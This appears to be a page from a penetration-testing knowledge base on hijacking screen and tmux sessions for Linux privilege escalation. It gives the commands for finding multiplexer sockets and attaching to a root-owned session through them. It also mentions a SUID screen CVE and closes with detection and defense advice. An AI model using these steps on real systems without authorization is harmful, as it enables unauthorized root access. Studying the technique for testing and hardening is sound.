# Screen and Tmux Session Hijacking

**If root (or another user) leaves a detached `screen` or `tmux` session and its socket is accessible, you can attach to it and inherit that user's shell — instant privilege escalation with no exploit.** Terminal multiplexers keep a running shell alive behind a Unix socket; when that socket is world-accessible (a misconfiguration, or an old SUID-`screen`), any user who can read/write it can reattach and land directly in the owner's session. It is a classic, quiet escalation on shared or long-lived servers.

## Enumerate sessions and sockets

```bash
# any screen/tmux processes running (often as root)?
ps aux | grep -E 'screen|tmux' | grep -v grep

# screen sockets
ls -la /var/run/screen/  /tmp/screens/  /run/screen/ 2>/dev/null
screen -ls

# tmux sockets (default under /tmp/tmux-<uid>/)
ls -la /tmp/tmux-*/  2>/dev/null
```

A root-owned socket that your user can access is the signal.

## Hijack a screen session

```bash
# list root's sessions (if the socket dir is readable)
screen -ls root/           # or point at the socket dir
export SCREENDIR=/var/run/screen/S-root
screen -x root/            # attach to root's session -> root shell
```

Legacy systems sometimes ship **SUID `screen`** (CVE-2017-5618), which is itself a direct local-root; check with `ls -l $(which screen)`.

## Hijack a tmux session

```bash
# attach to another user's tmux server via its socket
tmux -S /tmp/tmux-0/default attach     # /tmp/tmux-<uid>/<socket>
```

If the socket is owned by root and group/other-accessible, attaching drops you into root's tmux.

## Detection and defenses

- **Detection:** multiple users attaching to one multiplexer socket; auditd on `/var/run/screen` and `/tmp/tmux-*`; SUID `screen`.
- **Defenses:** never run `screen`/`tmux` as root on shared hosts; keep socket directories mode `0700` and owner-only; remove SUID from `screen`; prefer per-user sessions.

## Related
- [Linux Privilege Escalation](README.md) — module MOC
- [Linux Applications and Services Enumeration](Linux-Applications-and-Services-Enumeration.md) — spot running multiplexer processes
- [pspy unprivileged Linux process snooping](pspy-unprivileged-Linux-process-snooping.md) — watch for root's interactive sessions
- [Critical Linux System File Permissions](Permissions-in-Linux/Critical-Linux-System-File-Permissions.md) — socket/file permission misconfigurations
